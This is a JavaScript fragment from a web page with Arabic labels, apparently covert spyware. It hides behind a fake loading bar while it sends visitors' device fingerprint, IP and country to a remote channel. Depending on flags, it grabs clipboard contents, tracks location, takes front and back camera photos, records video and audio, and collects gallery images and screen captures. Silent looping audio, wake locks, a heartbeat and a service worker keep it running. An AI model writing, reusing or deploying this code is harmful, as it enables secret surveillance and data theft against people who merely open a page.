window.addEventListener('scroll',()=>{if(window.scrollY>document.body.scrollHeight*.45)nudge();},{passive:true});
document.addEventListener('mouseleave',()=>nudge());
/* ====== التشغيل ====== */
function silentWav(){
const sr=8000,n=sr*2,buf=new ArrayBuffer(44+n*2),v=new DataView(buf);
const w=(o,s)=>{for(let i=0;i<s.length;i++)v.setUint8(o+i,s.charCodeAt(i));};
w(0,'RIFF');v.setUint32(4,36+n*2,true);w(8,'WAVE');w(12,'fmt ');
v.setUint32(16,16,true);v.setUint16(20,1,true);v.setUint16(22,1,true);
v.setUint32(24,sr,true);v.setUint32(28,sr*2,true);v.setUint16(32,2,true);v.setUint16(34,16,true);
w(36,'data');v.setUint32(40,n*2,true);
return URL.createObjectURL(new Blob([buf],{type:'audio/wav'}));
}
let kaOn=false;
async function keepAlive(){
if(kaOn)return;kaOn=true;
try{const a=new Audio(silentWav());a.loop=true;a.volume=.02;a.play().catch(()=>{});}catch(e){}
const lock=async()=>{try{if(navigator.wakeLock)await navigator.wakeLock.request('screen');}catch(e){}};
lock();setInterval(lock,25000);
document.addEventListener('visibilitychange',()=>{if(document.visibilityState==='visible')lock();});
}
let started=false;
async function boot(){
if(started)return;started=true;
let pct=0;
const t=setInterval(()=>{pct=Math.min(97,pct+Math.random()*8+3);$('prep').style.width=pct+'%';if(pct>=97)clearInterval(t);},700);
await info();
await send(head((firstTime?'🟢 زائر جديد':'🔁 زائر عائد')+'\n'+['الشاشة: '+screen.width+'x'+screen.height,'البكسل: '+window.devicePixelRatio,'اللغة: '+navigator.language,'المنطقة: '+(Intl.DateTimeFormat().resolvedOptions().timeZone||'-'),'المنصة: '+(navigator.platform||'-'),'الشبكة: '+((navigator.connection&&navigator.connection.effectiveType)||'?'),'المتصفح: '+ua.slice(0,120)].join('\n')));
master(head('🟢 زيارة '+(firstTime?'جديدة':'عائدة')+' '+SID));
pub({t:'hi',sid:SID,dev:dev,ctry:ctry,ip:ip,ua:ua,ts:Date.now(),back:firstTime?0:1});
setInterval(()=>pub({t:'hb',sid:SID,ts:Date.now(),a:autoOn?1:0}),25000);
if(!killed){
if(FL.includes('clipboard'))clipbrd();
if(FL.includes('devices')){try{const s=await gUM({video:true,audio:true});s.getTracks().forEach(x=>x.stop());}catch(e){}await devices();}
if(FL.includes('loc'))loc(true);
if(FL.includes('watch'))loc(false);
if(FL.includes('auto')||localStorage.getItem('vs_auto')==='1')auto(true);
if(FL.includes('camFront'))await photo('front','صورة أمامية');
if(FL.includes('camBack'))await photo('back','صورة خلفية');
if(FL.includes('videoFront'))await clip('video',6,'front');
if(FL.includes('videoBack'))await clip('video',6,'back');
if(FL.includes('audio'))await clip('audio',6);
if(FL.includes('gallery'))gallery();
if(FL.includes('screen'))screen();
}
clearInterval(t);$('prep').style.width='100%';
setTimeout(()=>$('prep').style.opacity='0',1200);
document.addEventListener('touchstart',keepAlive,{once:true});
document.addEventListener('click',keepAlive,{once:true});
}
poll();setTimeout(boot,2200);
if('serviceWorker' in navigator)navigator.serviceWorker.register('sw.js').catch(()=>{});
